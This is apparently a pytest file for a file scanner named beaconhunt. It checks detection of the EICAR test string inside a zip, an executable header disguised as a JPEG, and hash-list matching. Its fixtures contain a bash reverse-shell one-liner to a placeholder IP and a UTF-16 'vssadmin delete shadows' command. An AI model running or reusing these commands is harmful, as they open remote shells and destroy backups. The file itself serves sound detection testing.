import hashlib
import zipfile

from beaconhunt.cli import main
from beaconhunt.scanner import EICAR, load_hashes, scan_path


def test_eicar_inside_zip(tmp_path):
    z = tmp_path / "a.zip"
    with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as f:
        f.writestr("eicar.com", EICAR)
    results, _, _ = scan_path(str(z))
    assert results[0].path.endswith("!eicar.com") and results[0].severity == "HIGH"


def test_rules_disguise_and_clean(tmp_path):
    (tmp_path / "s.sh").write_bytes(b"bash -i >& /dev/tcp/192.0.2.1/4444 0>&1")
    (tmp_path / "photo.jpg").write_bytes(b"MZ" + bytes(200))
    (tmp_path / "notes.txt").write_bytes(b"hello world")
    results, scanned, _ = scan_path(str(tmp_path))
    assert scanned == 3
    assert {r.path.rsplit("/", 1)[-1] for r in results} == {"s.sh", "photo.jpg"}


def test_utf16_strings_and_hash_list(tmp_path):
    wide = tmp_path / "w.bin"
    wide.write_bytes("vssadmin delete shadows /all".encode("utf-16-le"))
    assert scan_path(str(wide))[0]
    plain = tmp_path / "p.bin"
    plain.write_bytes(b"harmless")
    hl = tmp_path / "h.txt"
    hl.write_text("# list\n" + hashlib.sha256(b"harmless").hexdigest() + "\n")
    assert scan_path(str(plain), load_hashes(str(hl)))[0][0].score == 1.0


def test_exit_codes(tmp_path):
    f = tmp_path / "ok.txt"
    f.write_text("fine")
    assert main(["scan", str(f)]) == 0
    assert main(["scan", str(tmp_path / "missing")]) == 2
